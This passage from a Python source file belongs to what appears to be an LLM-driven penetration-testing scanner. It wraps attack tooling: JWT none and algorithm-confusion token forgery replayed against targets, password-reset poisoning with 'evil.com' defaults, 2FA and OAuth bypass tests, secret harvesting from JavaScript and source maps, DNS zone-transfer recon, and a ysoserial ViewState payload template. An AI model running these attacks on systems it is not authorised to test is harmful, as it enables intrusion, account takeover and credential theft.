                               "(-p ViewState -g TypeConfuseDelegate -c \"<cmd>\" --generator=<gen>) "
                               "and POST it as __VIEWSTATE. Do not report RCE without a working payload.")

        # If a serialized blob was detected, report which gadget generators are actually installed on
        # Kali so the operator/LLM can craft a working payload immediately (ysoserial for Java,
        # ysoserial.net for ViewState, phpggc for PHP). Auto-firing an RCE gadget is intentionally
        # left manual — the gadget chain and injection point are app-specific and high-impact.
        if results:
            tools_out, _te, _tc = self._ssh(
                "for t in ysoserial phpggc ysoserial.net; do command -v $t >/dev/null 2>&1 && echo $t; done; "
                "ls /usr/share/ysoserial* /opt/ysoserial* /opt/phpggc* 2>/dev/null | head -3", timeout=12)
            avail = (tools_out or "").strip()
            if avail:
                results.append(f"[+] gadget generators available on Kali: {avail.replace(chr(10), ', ')}")
            else:
                results.append("[i] no gadget generator found on Kali — install ysoserial / phpggc "
                               "(or ysoserial.net for ViewState) to craft a working payload.")

        return True, "\n".join(results) if results else "[*] No deserialization indicators found."

    # -- M1: Cache Poisoning Testing --

    # -- M6: Rate Limiting Testing --
    def _tool_rate_limit_test(self, args: dict) -> tuple[bool, str]:
        """Test if rate limiting is implemented."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        count = args.get("count", 30)
        cookie = self._get_cookie_flag()
        
        safe_count = int(count)
        out, err, code = self._ssh(
            f"for i in $(seq 1 {safe_count}); do curl -s -o /dev/null -w '%{{http_code}}\\n' {self._sanitize_shell_arg(url)}{cookie} 2>/dev/null; done",
            timeout=60)
        
        resp = out or err or ""
        status_codes = [l.strip() for l in resp.split("\n") if l.strip()]
        
        results = [f"[*] Sent {count} requests to {url}"]
        code_counts = {}
        for sc in status_codes:
            code_counts[sc] = code_counts.get(sc, 0) + 1
        
        for sc, cnt in sorted(code_counts.items()):
            results.append(f"  HTTP {sc}: {cnt}x")
        
        if "429" in code_counts:
            results.append("[*] Rate limiting IS implemented (429 returned).")
        elif all(sc == "200" for sc in status_codes):
            results.append("[!] NO RATE LIMITING detected - all requests returned 200!")
        
        return True, "\n".join(results)

    # -- M7: Clickjacking Test --
    def _tool_clickjacking_test(self, args: dict) -> tuple[bool, str]:
        """Test for clickjacking vulnerability."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._ssh(f"curl -s -I {self._sanitize_shell_arg(url)} 2>/dev/null", timeout=15)
        resp = out or err or ""
        
        results = []
        has_xfo = "x-frame-options" in resp.lower()
        has_csp_fa = "frame-ancestors" in resp.lower()
        
        if not has_xfo and not has_csp_fa:
            results.append("[!!!] CLICKJACKING VULNERABLE - No X-Frame-Options or CSP frame-ancestors!")
            results.append("[*] PoC: <iframe src='" + url + "' width='100%' height='500'></iframe>")
        elif has_xfo:
            for line in resp.split("\n"):
                if "x-frame-options" in line.lower():
                    results.append(f"[*] X-Frame-Options: {line.strip()}")
        if has_csp_fa:
            results.append("[*] CSP frame-ancestors present.")
        
        return True, "\n".join(results) if results else "[*] Clickjacking check done."

    # -- H2: JavaScript Analysis --
    def _tool_js_analyze(self, args: dict) -> tuple[bool, str]:
        """Rich JavaScript security analysis (wires the previously-orphaned JSAnalyzerTool): discovers
        JS files, extracts endpoints + secrets, maps DOM-XSS sinks (with source-nearby / high-risk),
        risky postMessage handlers and SPA routes, and flags exposed source maps. It also DEOBFUSCATES
        packed (p,a,c,k,e,d) and minified bundles before scanning, so secrets/endpoints hidden in
        obfuscated code surface. In-process via requests (no fragile curl-subprocess dependency)."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        try:
            from agenticscanner.tools.js_analyzer import JSAnalyzerTool
        except Exception as e:
            return False, f"js analyzer unavailable: {e}"
        try:
            _jb = __import__("jsbeautifier")
        except Exception:
            _jb = None
        jsa = JSAnalyzerTool()
        import requests as _rq
        sess = _rq.Session()
        sess.headers["User-Agent"] = "Mozilla/5.0 (AgenticScanner js_analyze)"
        try:
            page = sess.get(url, timeout=15, verify=False).text
        except Exception as e:
            return False, f"[js] page fetch failed: {e}"
        try:
            js_urls = (jsa._extract_js_urls(page, url) or {}).get("js_urls", [])
        except Exception:
            js_urls = []
        secrets, endpoints, sinks, routes, pmsg, smaps, deobfd = [], [], [], set(), [], [], []
        for ju in js_urls[:12]:
            try:
                content = sess.get(ju, timeout=15, verify=False).text
            except Exception:
                continue
            fn = ju.split("/")[-1][:40]
            scan, tag = content, ""
            if "eval(function(p,a,c,k,e" in content:
                scan, tag = self._unpack_packed(content), " (unpacked)"
                deobfd.append(fn)
            elif _jb and content and content.count("\n") < max(1, len(content) // 400):
                try:
                    scan, tag = _jb.beautify(content), " (beautified)"
                    deobfd.append(fn)
                except Exception:
                    pass
            try:
                for s in jsa._scan_secrets(scan):
                    secrets.append(f"{s.get('type', 'secret')}: "
                                   f"{(s.get('preview') or s.get('value') or '')[:40]} in {fn}{tag}")
                endpoints.extend(jsa._extract_endpoints(scan))
                for d in jsa._find_dom_xss(scan):
                    sinks.append(f"{d.get('sink', '?')}"
                                 f"{' [HIGH]' if d.get('high_risk') else ''}"
                                 f"{' src-nearby' if d.get('source_nearby') else ''} in {fn}")
                for r in jsa._extract_routes(scan):
                    routes.add(r if isinstance(r, str) else str(r))
                for pm in jsa._find_postmessage(scan):
                    if pm.get("potentially_vulnerable"):
                        pmsg.append(f"postMessage handler without origin validation in {fn}")
                sm = jsa._check_source_map(ju, content)
                if isinstance(sm, dict) and (sm.get("exposed") or sm.get("has_source_map") or sm.get("url")):
                    from urllib.parse import urljoin as _map_urljoin
                    smaps.append(_map_urljoin(ju, sm.get("url") or (ju + ".map")))
            except Exception as _ae:
                logger.debug(f"[js] analyze {fn} failed: {_ae}")
        # SOURCE-MAP RECONSTRUCTION: a live .map usually embeds the ORIGINAL de-minified source in
        # sourcesContent — the richest harvest (real variable names, full endpoint strings, comments,
        # stray secrets). Pull it and re-run secret/endpoint/route extraction on the real source.
        recovered_srcs = 0
        for smurl in list(dict.fromkeys(smaps))[:6]:
            try:
                import urllib.parse as _source_url
                mp = sess.get(_source_url.urljoin(url, smurl), timeout=15, verify=False).json()
            except Exception:
                continue
            srcs = mp.get("sourcesContent") or []
            names = mp.get("sources") or []
            for idx, src in enumerate(srcs):
                if not isinstance(src, str) or not src.strip():
                    continue
                recovered_srcs += 1
                sfn = (names[idx] if idx < len(names) else f"src{idx}").split("/")[-1][:40]
                try:
                    for s in jsa._scan_secrets(src):
                        secrets.append(f"{s.get('type', 'secret')}: "
                                       f"{(s.get('preview') or s.get('value') or '')[:40]} in {sfn} (sourcemap)")
                    endpoints.extend(jsa._extract_endpoints(src))
                    for r in jsa._extract_routes(src):
                        routes.add(r if isinstance(r, str) else str(r))
                except Exception:
                    pass
        endpoints = list(dict.fromkeys(endpoints))
        secrets = list(dict.fromkeys(secrets))
        out = [f"[js] {len(js_urls)} JS files | {len(secrets)} secrets | {len(endpoints)} endpoints | "
               f"{len(sinks)} DOM-XSS sinks | {len(pmsg)} risky postMessage | {len(smaps)} source-maps | "
               f"deobfuscated {len(deobfd)} | recovered {recovered_srcs} original source(s)"]
        for s in secrets[:15]:
            out.append(f"  [!!!] SECRET: {s}")
        for sm in smaps[:5]:
            out.append(f"  [!] SOURCE MAP EXPOSED (original source recoverable): {sm}")
        for d in sinks[:12]:
            out.append(f"  [dom-xss] {d}")
        for p in pmsg[:6]:
            out.append(f"  [postmessage] {p}")
        for ep in endpoints[:30]:
            out.append(f"  endpoint: {ep}")
        for r in list(routes)[:15]:
            out.append(f"  spa-route: {r}")
        # WIRING: feed JS-discovered endpoints + SPA routes into the web_audit active-scan pool
        # (self._discovered_requests -> extra_requests) so they get ACTIVELY tested, not just printed
        # to the LLM. Relative endpoints are resolved against the page URL; _ingest scopes + dedups.
        try:
            from urllib.parse import urljoin as _uj
            _abs = [(_e if _e.startswith(("http://", "https://")) else _uj(url, _e))
                    for _e in (list(endpoints) + list(routes)) if isinstance(_e, str) and _e.strip()]
            _n = self._ingest_browser_requests({"links": _abs})
            if _n:
                out.append(f"  [+] queued {_n} JS-discovered endpoint(s)/route(s) for active web_audit testing")
        except Exception as _we:
            logger.debug(f"[js] endpoint wiring failed: {_we}")
        return True, "\n".join(out)

    def _unpack_packed(self, content: str) -> str:
        """Deterministically unpack a Dean-Edwards p,a,c,k,e,d eval() packer (the most common JS
        obfuscation) WITHOUT executing any JS: substitute each base-radix token in the payload with
        its dictionary word. Returns unpacked source, or the original if it isn't a recognized packer."""
        try:
            import string
            m = re.search(r"\}\s*\(\s*'(.*?)'\s*,\s*(\d+)\s*,\s*(\d+)\s*,\s*'(.*?)'\.split\('\|'\)", content, re.S)
            if not m:
                return content
            payload = m.group(1).encode().decode("unicode_escape")
            radix, words = int(m.group(2)), m.group(4).split("|")
            digits = string.digits + string.ascii_lowercase

            def _val(tok):
                n = 0
                for ch in tok:
                    d = digits.find(ch.lower())
                    if d < 0 or d >= radix:
                        return -1
                    n = n * radix + d
                return n

            def _repl(mm):
                v = _val(mm.group(0))
                return words[v] if 0 <= v < len(words) and words[v] else mm.group(0)

            return re.sub(r"\b\w+\b", _repl, payload)
        except Exception:
            return content

    # -- DNS Recon (wire osint_tools) --
    # -- M13: OSINT Tools --
    def _tool_shodan_search(self, args: dict) -> tuple[bool, str]:
        """Search Shodan for host information (requires SHODAN_API_KEY)."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        api_key = config.osint.shodan_api_key
        if not api_key:
            # Fallback: use curl to shodan without API
            out, err, code = self._ssh(
                f"curl -s 'https://internetdb.shodan.io/{target}' 2>/dev/null",
                timeout=30)
            return True, f"Shodan InternetDB:\n{self._truncate(out or err)}"
        
        out, err, code = self._ssh(
            f"curl -s 'https://api.shodan.io/shodan/host/{target}?key={api_key}' 2>/dev/null",
            timeout=30)
        return True, f"Shodan:\n{self._truncate(out or err)}"

    def _tool_wayback_urls(self, args: dict) -> tuple[bool, str]:
        """Fetch historical URLs from Wayback Machine."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        out, err, code = self._ssh(
            f"echo '{target}' | waybackurls 2>/dev/null | head -100 || "
            f"curl -s 'https://web.archive.org/cdx/search/cdx?url={target}/*&output=text&fl=original&collapse=urlkey&limit=100' 2>/dev/null",
            timeout=60)
        return True, f"Wayback URLs:\n{self._truncate(out or err)}"

    def _tool_theharvester(self, args: dict) -> tuple[bool, str]:
        """Harvest emails, subdomains from public sources."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        out, err, code = self._ssh(
            f"theHarvester -d {target} -b google,bing,crtsh -l 200 2>/dev/null || "
            f"echo 'theHarvester not available'",
            timeout=120)
        return True, self._truncate(out or err)

    def _tool_dns_recon(self, args: dict) -> tuple[bool, str]:
        """Perform DNS reconnaissance including zone transfer testing."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        
        out, err, code = self._ssh(
            f"dnsrecon -d {target} -t std 2>/dev/null && "
            f"echo '---ZONE TRANSFER---' && "
            f"dnsrecon -d {target} -t axfr 2>/dev/null || "
            f"dig ANY {target} +noall +answer 2>/dev/null",
            timeout=60)
        
        result = out or err or ""
        analysis = []
        if "zone transfer" in result.lower() and "successful" in result.lower():
            analysis.append("[!!!] DNS ZONE TRANSFER POSSIBLE!")
        
        return True, "\n".join(analysis) + f"\n{self._truncate(result)}"

    # -- M12: Set Auth Cookies --

    # -- Login and capture session --
    def _tool_login_and_scan(self, args: dict) -> tuple[bool, str]:
        """Use the same protected-page proof as login; never infer auth from cookies."""
        forwarded = dict(args)
        forwarded.setdefault("user_field", args.get("username_field", "username"))
        forwarded.setdefault("pass_field", args.get("password_field", "password"))
        forwarded.setdefault("recrawl", "false")
        return self._tool_login(forwarded)

    # ── API Security Tool Handlers (Phase C) ──

    def _tool_api_discover(self, args: dict) -> tuple[bool, str]:
        """Discover OpenAPI/Swagger specification for the target."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        headers = {k: v for k, v in (self._auth_headers or {}).items()}
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        result = api.discover_spec(url, headers=headers if headers else None)
        from agenticscanner.infra.api_session import register_api_spec
        data = result.parsed_data or {}
        document = data.pop("_api_spec_document", None)
        document_base = data.pop("_api_spec_base_url", url)
        if result.success and document is not None:
            try:
                register_api_spec(self, document, document_base)
            except (ValueError, TypeError):
                return False, "API specification could not be registered as validated coverage metadata."
        return result.success, f"[API Spec Discovery]\n{result.stdout[:3000]}"

    def _tool_api_bola(self, args: dict) -> tuple[bool, str]:
        """Test for BOLA/IDOR — broken object level authorization."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        id_param = args.get("param", args.get("id_param", "id"))
        valid_id = args.get("valid_id", "1")
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        from agenticscanner.infra.api_session import capture_api_runtime
        with capture_api_runtime(self, url, "api_bola") as runtime:
            result = api.test_bola(url, id_param=id_param, valid_id=str(valid_id),
                                   headers=headers if headers else None)
        data = result.parsed_data or {}
        if runtime["incomplete"] or not runtime["observed"] or data.get("incomplete"):
            return False, "API runtime coverage incomplete; BOLA result requires review."
        if data.get("vulnerable"):
            prefix = "[!!!] BOLA CONFIRMED"
        elif data.get("candidate_ids"):
            prefix = "[*] BOLA candidates only — a second verified identity is required"
        else:
            prefix = "[*] BOLA not detected in the executed checks"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_api_bfla(self, args: dict) -> tuple[bool, str]:
        """Test for BFLA — broken function level authorization."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        from agenticscanner.infra.api_session import capture_api_runtime
        from agenticscanner.infra.identity_session import identity_context
        identity = identity_context(self, url)
        with capture_api_runtime(self, url, "api_bfla") as runtime:
            result = api.test_bfla(
                url, user_headers=headers if headers else None,
                identity_verified=identity["verified"], user_role=identity["role"])
        data = result.parsed_data or {}
        if runtime["incomplete"] or not runtime["observed"] or data.get("incomplete"):
            return False, "API runtime coverage incomplete; BFLA result requires review."
        if data.get("vulnerable"):
            prefix = "[!!!] BFLA CONFIRMED"
        elif data.get("candidate_endpoints"):
            prefix = "[*] BFLA candidates only — verified low-privilege role required"
        else:
            prefix = "[*] BFLA not detected in the executed checks"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_api_ratelimit(self, args: dict) -> tuple[bool, str]:
        """Test API rate limit bypass techniques."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        method = re.sub(r'[^A-Z]', '', args.get("method", "GET").upper()) or "GET"
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        from agenticscanner.infra.api_session import capture_api_runtime
        with capture_api_runtime(self, url, "api_ratelimit") as runtime:
            result = api.test_rate_limit_bypass(url, method=method,
                                              headers=headers if headers else None)
        data = result.parsed_data or {}
        if runtime["incomplete"] or not runtime["observed"] or data.get("incomplete"):
            return False, "API runtime coverage incomplete; rate limit result requires review."
        vuln = data.get("vulnerable", False)
        prefix = "[!!!] RATE LIMIT BYPASS FOUND" if vuln else "[*] Rate limit bypass not found"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_api_mass_assign(self, args: dict) -> tuple[bool, str]:
        """Test for mass assignment vulnerabilities."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        method = re.sub(r'[^A-Z]', '', args.get("method", "PUT").upper()) or "PUT"
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        from agenticscanner.infra.api_session import capture_api_runtime
        with capture_api_runtime(self, url, "api_mass_assign") as runtime:
            result = api.test_mass_assignment(
                url, method=method, headers=headers if headers else None,
                verify_readback=True)
        data = result.parsed_data or {}
        if runtime["incomplete"] or not runtime["observed"] or data.get("incomplete"):
            return False, "API runtime coverage incomplete; mass assignment result requires review."
        if data.get("vulnerable"):
            prefix = "[!!!] MASS ASSIGNMENT VULNERABILITY FOUND"
        elif data.get("candidate_fields"):
            prefix = "[*] Mass assignment candidates only — persistent readback was not proven"
        else:
            prefix = "[*] Mass assignment not detected in the executed checks"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_api_full_scan(self, args: dict) -> tuple[bool, str]:
        """Run the API bundle: spec discovery, BFLA and rate-limit checks."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        from agenticscanner.infra.api_session import capture_api_runtime
        with capture_api_runtime(self, url, "api_full_scan") as runtime:
            result = api.full_scan(url, headers=headers if headers else None)
        if runtime["incomplete"] or not runtime["observed"]:
            return False, "API runtime coverage incomplete; full scan result requires review."
        return result.success, self._truncate(result.stdout)

    def _tool_api_audit(self, args: dict) -> tuple[bool, str]:
        """Run comprehensive API security audit — discovers spec, enumerates endpoints,
        and tests for BOLA, BFLA, mass assignment, rate limit bypass, HPP, and injection vulnerabilities.
        
        Args:
            url: Target API base URL (required)
            max_endpoints: Maximum endpoints to test (default: 50)
            max_requests_per_endpoint: Maximum requests per endpoint (default: 15)
            timeout: Request timeout in seconds (default: 10)
            include_injection_tests: Include SQLi/NoSQLi/command injection tests (default: true)
        """
        import asyncio
        
        url = self._validate_url(args.get("url", "")) or self._get_target()
        if not url:
            return False, "ERROR: Invalid URL"
        if not url.startswith("http"):
            url = "http://" + url
        
        try:
            max_endpoints = int(args.get("max_endpoints", 50))
        except (OverflowError, TypeError, ValueError):
            max_endpoints = 50
        max_endpoints = max(1, min(max_endpoints, 100))
        
        try:
            max_requests = int(args.get("max_requests_per_endpoint", 15))
        except (OverflowError, TypeError, ValueError):
            max_requests = 15
        max_requests = max(1, min(max_requests, 30))
        
        try:
            timeout = int(args.get("timeout", 10))
        except (OverflowError, TypeError, ValueError):
            timeout = 10
        timeout = max(1, min(timeout, 30))
        
        include_injection = args.get("include_injection_tests", True)
        if isinstance(include_injection, str):
            include_injection = include_injection.strip().lower() in ("true", "1", "yes", "on")
        
        # Build headers with auth
        headers = {
            "User-Agent": "Mozilla/5.0 (compatible; API-Audit/1.0)",
            "Accept": "application/json, */*",
        }
        for k, v in (self._auth_headers or {}).items():
            headers[k] = v
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        
        # Run the async audit
        try:
            from agenticscanner.scanners.api_audit import run_api_audit
            result = asyncio.run(run_api_audit(
                executor=self,
                base_url=url,
                max_endpoints=max_endpoints,
                max_requests_per_endpoint=max_requests,
                timeout=timeout,
                include_injection_tests=include_injection,
                headers=headers,
            ))
        except Exception as e:
            return False, f"api_audit error: {type(e).__name__}: {e}"
        
        # Format output
        lines = [f"[api_audit] Target: {url}"]
        lines.append(f"  Spec found: {'Yes' if result.spec_found else 'No'}")
        if result.spec_found:
            lines.append(f"  Spec URL: {result.spec_url}")
        lines.append(f"  Endpoints discovered: {result.endpoints_discovered}")
        lines.append(f"  Endpoints tested: {result.endpoints_tested}")
        lines.append(f"  Requests attempted: {result.requests_attempted}")
        lines.append(f"  Request budget denials: {result.budget_denials}")
        lines.append(f"  Injection tests: {'enabled' if include_injection else 'disabled'}")
        lines.append(f"  Duration: {result.duration_seconds:.2f}s")

        if result.coverage_gaps:
            lines.append("\n[!] Coverage gaps:")
            for gap in result.coverage_gaps:
                lines.append(f"  - {gap}")

        if result.errors:
            lines.append(f"\n[!] Errors:")
            for err in result.errors:
                lines.append(f"  - {err}")
        
        if result.vulnerabilities:
            confirmed = [v for v in result.vulnerabilities if v.get("verified") is True]
            other = [v for v in result.vulnerabilities if v.get("verified") is not True]
            
            if confirmed:
                lines.append(f"\n[!!!] CONFIRMED VULNERABILITIES ({len(confirmed)}):")
                for v in confirmed[:30]:
                    lines.append(f"  [{(v.get('severity', '?')).upper()}] {v.get('type')} in "
                                 f"'{v.get('parameter', v.get('field', v.get('endpoint', '')))}' @ {v.get('endpoint', '')}")
                    lines.append(f"       {str(v.get('evidence', ''))[:160]}")
            
            if other:
                lines.append(f"\n[*] Other findings ({len(other)}):")
                for v in other[:15]:
                    lines.append(f"  [{v.get('severity', '?')}] {v.get('type')} @ {v.get('endpoint', '')}")
        else:
            lines.append("\n[*] No vulnerabilities detected in the executed checks; review coverage before drawing conclusions.")

        if result.candidates:
            lines.append(f"\n[*] Review candidates ({len(result.candidates)}; NOT confirmed vulnerabilities):")
            for candidate in result.candidates[:30]:
                lines.append(f"  - {candidate.get('type')} @ {candidate.get('endpoint')}: "
                             f"{candidate.get('reason', 'additional verification required')}")

        if result.coverage:
            # Preserve the legacy snapshot and publish the same live model consumed by
            # JSON/HTML/session reporting. No second, synthetic coverage representation.
            if not hasattr(self, "_api_audit_coverage"):
                self._api_audit_coverage = []
            from copy import deepcopy
            from hashlib import sha256
            coverage_snapshot = {"seed_id": sha256(url.encode()).hexdigest()[:20],
                                 "coverage": deepcopy(result.coverage.export_state())}
            self._api_audit_coverage.append(coverage_snapshot)
            from agenticscanner.infra.api_session import register_api_audit_coverage
            register_api_audit_coverage(self, url, result.coverage)
            lines.append(f"\n[+] API coverage recorded (spec: {result.coverage.spec_sha256[:16]}...)")

        if result.incomplete or result.errors:
            lines.insert(0, "INCOMPLETE: some configured work failed, was blocked or remained unattempted; findings are retained.")
            return False, self._truncate("\n".join(lines), 9000)
        
        return True, self._truncate("\n".join(lines), 9000)

    # ── Auth Attack Tool Handlers (Phase D) ──

    def _tool_auth_jwt_none(self, args: dict) -> tuple[bool, str]:
        """Test JWT 'none' algorithm bypass — forge none-alg variants and REPLAY them against the
        target so the server's ACCEPTANCE of an unsigned token is what confirms the vuln (the tool
        used to only forge and never replay, so it always reported 'failed')."""
        token = args.get("token", "")
        url = self._validate_url(args.get("url", "")) or ""
        if not token:
            return False, "ERROR: No JWT token provided. Use jwt_test first to extract a token."
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        result = auth.jwt_none_attack(token)
        try:
            variants = (json.loads(result.stdout) or {}).get("variants", [])
        except Exception:
            variants = []
        if not variants:
            return True, f"[*] JWT none forging failed\n{result.stdout[:1500]}"
        if not url:
            return True, ("[*] JWT none variants forged but NOT confirmed — pass a protected 'url' to "
                          f"replay them and confirm server acceptance.\n{result.stdout[:1200]}")
        rep = auth.jwt_test_endpoint(url, variants[:8], headers=(self._auth_headers or None))
        accepted = (rep.parsed_data or {}).get("accepted", [])
        if accepted:
            return True, ("[!!!] JWT NONE ALGORITHM VULNERABLE — server ACCEPTED an unsigned forged "
                          f"token ({len(accepted)} variant(s) returned 2xx) at {url}\n{rep.stdout[:1500]}")
        return True, (f"[*] JWT none NOT exploitable — server rejected all forged variants at {url}\n"
                      f"{rep.stdout[:1000]}")

    def _tool_auth_jwt_alg(self, args: dict) -> tuple[bool, str]:
        """Test JWT algorithm confusion (RS256→HS256 / JWK injection) — forge variants and REPLAY
        them against the target so acceptance confirms the vuln."""
        token = args.get("token", "")
        url = self._validate_url(args.get("url", "")) or ""
        if not token:
            return False, "ERROR: No JWT token provided."
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        public_key = args.get("public_key", "")
        result = auth.jwt_alg_confusion(token, public_key=public_key if public_key else None)
        variants = [v.get("token", "") for v in (result.parsed_data or {}).get("variants", []) if v.get("token")]
        if not variants:
            return True, f"[*] JWT alg-confusion forging produced no variants\n{result.stdout[:1200]}"
        if not url:
            return True, ("[*] JWT alg-confusion variants forged but NOT confirmed — pass a protected "
                          f"'url' to replay them.\n{result.stdout[:1200]}")
        rep = auth.jwt_test_endpoint(url, variants[:8], headers=(self._auth_headers or None))
        accepted = (rep.parsed_data or {}).get("accepted", [])
        if accepted:
            return True, ("[!!!] JWT ALGORITHM CONFUSION CONFIRMED — server ACCEPTED a forged token "
                          f"({len(accepted)} variant(s) returned 2xx) at {url}\n{rep.stdout[:1500]}")
        return True, (f"[*] JWT alg confusion NOT confirmed — server rejected all forged variants at "
                      f"{url}\n{rep.stdout[:1000]}")

    def _tool_auth_oauth_state(self, args: dict) -> tuple[bool, str]:
        """Test OAuth state parameter bypass (CSRF on OAuth)."""
        auth_url = self._validate_url(args.get("url", args.get("auth_url", ""))) or ""
        if not auth_url:
            return False, "ERROR: No OAuth authorization URL provided."
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        client_id = args.get("client_id", "")
        redirect_uri = args.get("redirect_uri", "")
        result = auth.oauth_state_bypass(auth_url, client_id=client_id,
                                         redirect_uri=redirect_uri)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] OAUTH STATE BYPASS CONFIRMED" if vuln else "[*] OAuth state bypass not confirmed"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_auth_pwd_reset(self, args: dict) -> tuple[bool, str]:
        """Test password reset poisoning via Host header."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        email = args.get("email", "attacker@evil.com")
        evil_host = args.get("evil_host", "evil.com")
        result = auth.password_reset_poisoning(url, email=email)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] PASSWORD RESET POISONING CONFIRMED" if vuln else "[*] Password reset poisoning not confirmed"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_auth_2fa_bypass(self, args: dict) -> tuple[bool, str]:
        """Test 2FA bypass techniques."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        cookie = args.get("session_cookie", next(iter(self._auth_cookies.values()), ""))
        result = auth.test_2fa_bypass(url, session_cookie=cookie)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] 2FA BYPASS CONFIRMED" if vuln else "[*] 2FA bypass not confirmed"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_auth_session_fix(self, args: dict) -> tuple[bool, str]:
        """Test for session fixation vulnerability."""
        login_url = self._validate_url(args.get("url", args.get("login_url", ""))) or ""
        protected_url = self._validate_url(args.get("protected_url", login_url)) or login_url
        if not login_url:
            return False, "ERROR: No login URL provided."
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        result = auth.test_session_fixation(login_url, protected_url=protected_url)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] SESSION FIXATION CONFIRMED" if vuln else "[*] Session fixation not confirmed"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    _REAL_USER_AGENTS = (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0",
    )

    _NOSQL_ERROR_SIGNATURES = [
        "mongoerror", "mongo", "bson", "mongoose", "couchdb", "unexpected token",
        "casterror", "e11000", "$where", "failed to parse", "not a valid objectid",
        "cannot use '$", "unknown operator",
    ]

    _CRAWL_SKIP_EXT = (
        ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico", ".woff", ".woff2",
        ".ttf", ".eot", ".pdf", ".zip", ".gz", ".tar", ".mp4", ".mp3", ".webp", ".map",
    )

    _SQL_ERROR_SIGNATURES = {
        "MySQL": ["you have an error in your sql syntax", "warning: mysql", "mysqli_sql_exception",
                  "mysqli_", "mysql_fetch", "mysql_num_rows", "supplied argument is not a valid mysql",
                  "check the manual that corresponds to your mysql",
                  "check the manual that corresponds to your mariadb"],
        "PostgreSQL": ["pg_query(", "pg::syntaxerror", "pg::", "psql:", "syntax error at or near",
                       "unterminated quoted string at or near", "pg_catalog"],
